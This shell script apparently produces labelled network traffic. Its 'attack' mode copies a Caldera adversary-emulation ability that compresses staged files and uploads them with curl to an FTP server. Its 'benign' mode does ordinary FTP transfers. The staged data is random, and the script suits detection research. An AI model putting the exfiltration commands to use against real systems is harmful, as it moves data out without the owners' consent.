#!/bin/sh
# Modes: attack = Caldera stockpile ability d754878c-17dd-46dc-891c-a993f8a10336 "Exfil Compressed Archive to FTP Server",
# linux/sh executor, command copied verbatim with the facts filled in (host.dir.compress, paw, ftp.server.address, ftp.user.*).
# benign = ordinary FTP use with the same client and server: list, download, upload of a normal file.
set -e
host="$1"; mode="${2:-attack}"
sleep 2
mkdir -p /tmp/staged && for i in 1 2 3; do head -c 4000 /dev/urandom | base64 > /tmp/staged/doc$i.txt; done
tar -czf /tmp/staged.tar.gz -C /tmp staged
case "$mode" in
  attack)
    # stockpile d754878c, platforms.linux.sh.command (paw = "lmzfqw", a Caldera-style 6-letter agent id)
    LocalFile='/tmp/staged.tar.gz';
    RemoteName="$(date '+%Y%m%d%H%M%S')-exfil-lmzfqw-$(basename $LocalFile)";
    curl -T /tmp/staged.tar.gz ftp://$host/$RemoteName --user caldera:'exfilpass'
    sleep 1
    # second operation run (Caldera repeats the ability per agent/operation)
    LocalFile='/tmp/staged.tar.gz';
    RemoteName="$(date '+%Y%m%d%H%M%S')-exfil-qkxjdp-$(basename $LocalFile)";
    curl -T /tmp/staged.tar.gz ftp://$host/$RemoteName --user caldera:'exfilpass'
    ;;
  benign)
    curl -s ftp://$host/ --user caldera:'exfilpass'
    curl -s -o /tmp/readme.txt ftp://$host/readme.txt --user caldera:'exfilpass'
    echo "meeting notes" > /tmp/notes-2026-12.txt
    curl -T /tmp/notes-2026-12.txt ftp://$host/notes-2026-12.txt --user caldera:'exfilpass'
    curl -T /tmp/staged.tar.gz ftp://$host/backup-20261205.tar.gz --user caldera:'exfilpass'
    ;;
  *) echo "Error: unknown mode $mode" >&2; exit 2;;
esac
